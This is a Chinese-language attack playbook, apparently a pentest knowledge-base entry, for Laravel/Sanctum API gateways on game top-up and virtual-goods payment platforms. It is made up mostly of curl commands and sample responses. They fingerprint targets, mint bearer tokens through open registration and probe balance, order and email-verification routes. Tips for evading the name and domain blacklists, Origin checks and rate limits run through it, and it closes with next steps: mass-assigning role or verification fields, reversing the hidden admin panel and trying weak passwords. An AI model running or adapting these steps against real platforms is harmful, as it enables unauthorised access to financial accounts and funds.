## 一、适用面与前置
- 目标类型：Laravel + Sanctum 的自研资金平台 API 网关（游戏充值/代充、点卡、虚拟商品类），`/api/*` JSON，响应包裹 `{code:200,message,payload}`。
- 命中特征：存在 `POST /api/register`、`POST /api/login`、`/api/email/verify` 一类 Laravel 默认 Sanctum 路由；未鉴权时 `/api/me` 返回 401 `{"message":"Unauthenticated."}` 或重定向到混淆后台路径（本例 `/ops-access-<hash>`）。
- 前置条件：仅需 HTTPS 出网；**无需账号/邀请码/图形验证码**。但注册有两条软校验：`Origin` 必须为真实前台域名；`name` 需真实姓名格式、邮箱域名不能是 example.com 等黑名单域。
- 环境：代理环境 `--noproxy '*'` 直连（避开 fake-ip）；带完整浏览器 UA。

## 二、复现步骤

### 0) 指纹（确认是 Laravel API 网关 + 开放注册）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36'
# 判断鉴权口径：401 JSON = Laravel API；302 到 /ops-access-* = 后台入口做了路径混淆
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{redirect_url}\n' 'https://<TARGET>/api/me'
# 匿名只读面（顺带取支付通道/商品档位，见 KB 条目 689）
curl -sk --noproxy '*' -A "$UA" 'https://<TARGET>/api/payment-method'
```

### 1) 开放自注册 → 直接下发 Sanctum Bearer 令牌（核心判据）
```bash
curl -sk --noproxy '*' -A "$UA" -X POST 'https://<TARGET>/api/register' \
 -H 'Content-Type: application/json' \
 -H 'Accept: application/json' \
 -H 'Origin: https://<FRONTEND_DOMAIN>' \
 -d '{"name":"Maria Santos","phone_number":"09998887777",
 "email":"qa<salt>@target40.example.com","password":"QaProbe!2026",
 "password_confirmation":"QaProbe!2026"}'
```
命中回显（脱敏保留结构）：
```json
{"code":200,"payload":{"token":"1075|UUwFxjiHDNFgN2Z1CySPPIurlPaPOaJUzoqDDta6218ae4bd",
 "user":{"id":433,"name":"Maria Santos","role":"Customer",
 "affiliate":{"status":"inactive","balance":0}}}}
```
判据：HTTP 200，`payload.token` 形如 `<自增id>|<40位明文>`（Sanctum PersonalAccessToken 格式），且 `payload.user.role` 回显角色字段（Customer）。**令牌就是可直接用的 `Authorization: Bearer` 凭据**，不需再登录。

### 2) 用令牌打资金读链（判「令牌真实有效 vs 被拦在哪一层」）
```bash
T='1075|UUwFx...'
for p in me balance order deposit; do
 curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $T" \
 -w "\n== $p %{http_code}\n" "https://<TARGET>/api/$p"; done
```
实测每一条都回 `401 {"message":"Email not verified"}`。
判据解读：
- 若返回 `{"message":"Unauthenticated."}` → 令牌无效（没走到 Sanctum 认证），回第 1 步查 token 是否被截断。
- 若返回 `{"message":"Email not verified"}` → **认证已通过**，是 `verified` 中间件在拦 → 会话真实有效，只差邮箱验证。这就是本条漏洞的成立证据。

### 3) 邮箱验证面探测（决定能否越过最后一道门）
```bash
# 未验证邮箱的验证/重发路由通常只接受 GET（POST 探得 405）
for p in email/verify email/resend email/verification-notification \
 verify-email resend-verification email/verification; do
 curl -sk --noproxy '*' -A "$UA" -o /dev/null -w "$p %{http_code}\n" "https://<TARGET>/api/$p"; done
```
- GET-only 说明它是要点「邮件里的签名链接」（必须能收邮件、且带 hash+签名 query）；无 SMTP 可达性时此门不可越。
- 若注册邮箱可控（真实可收信邮箱），走完验证后重取 token 即可读 `/api/balance` 等资金面。
- 尝试 `PATCH/PUT /api/user` 或 `/api/profile` 直接置 `email_verified_at`：多数 Laravel 实现不开放该字段（422），但值得一试（有副作用，仅打自建账号）。

### 4) 负控/校验面（避免误报为「无校验裸注册」）
```bash
# 域名黑名单：example.com 应 422
curl -sk --noproxy '*' -A "$UA" -X POST 'https://<TARGET>/api/register' -H 'Content-Type: application/json' \
 -H 'Origin: https://<FRONTEND_DOMAIN>' \
 -d '{"name":"Maria Santos","phone_number":"09998887777","email":"test@example.com","password":"QaProbe!2026","password_confirmation":"QaProbe!2026"}'
# 姓名黑名单："QA Probe"/"QaProbe" 应 422 "Registration with this name is not allowed"
```
实测：example.com → 422 `Registration with this email domain is not allowed`；`QA Probe`/`QaProbe` → 422 `Registration with this name is not allowed`；`Maria Santos` 通过。证明有软校验但不是「无防护」，注册成功也不是随便填。

## 三、判定成立的三件证据
1. `POST /api/register` 无凭据 → 200 且下发 Sanctum 格式 `token` + role 字段；
2. 该 token 请求 `/api/me` 返回 `Email not verified`（而非 `Unauthenticated`）→ 认证层已过，会话真实有效；
3. 同步匿名可读 `/api/payment-method`、`/api/product-items/{id}`（支付通道 + 成本价），与注册面串联成完整下单/充值路径地图。

## 四、失败时的常见原因
- **401 `Unauthenticated`**：token 复制被截断，或把 `|` 后面的明文丢了；Bearer 后须带完整 `<id>|<hash>`。
- **422 「Registration with this email domain is not allowed」**：换 gmail/outlook 等非黑名单域名；别用 example.com。
- **422 「Registration with this name is not allowed」**：name 需真实姓名格式（`First Last`），不要带 QA/Test/probe 字样。
- **419/CORS 相关失败**：`Origin` 必须为真实前台域名（本例前台 `https://<frontend>` 与 API 域 `admin.<...>` 不同源，靠 `Origin` 头放行）；同时带 `Accept: application/json`。
- **429 / x-ratelimit-limit: 5**：本网关限频 5 次/窗口，注册探测要慢（间隔 ≥ 数秒），被限就先停手换时间窗。
- **拿到 token 但全部 `Email not verified`**：这是正常结果——本漏洞的落点就是「会话到手、资金读链被邮箱门挡住」，别硬刷资金接口浪费时间，转向邮箱验证面或后台入口逆向。
- **后台登录口**：不是 `/login`，是 `/ops-access-<hash>`（Laravel session `lupon_admin_panel_session`，需 email+password+`_token`）；从首页 JS bundle 里可 grep 出此路径。

## 五、边界与后续
- 本条产出：**无凭据铸造带 role 字段的会员账号 + 有效 API 会话**，并测绘出「注册 → 认证通过 → 邮箱验证门 → 资金读面」的精确卡点。本身未取得提现/管理员权限（被 Email not verified 拦）。
- 后续方向：① 若能收信走完邮箱验证 → 直接读资金面（余额/订单/充值记录）；② 测试 PATCH 用户接口能否直接改 `email_verified_at`/`role`；③ 从 `/ops-access-*` 入口 JS bundle 逆向管理/提现 API，结合越权读或弱口令；④ 与本目标其他面（匿名建单 690、匿名成本价读 689）合并成完整资金链路报告。
- 入库/报告时对客户名与真实域名脱敏为目标代号。
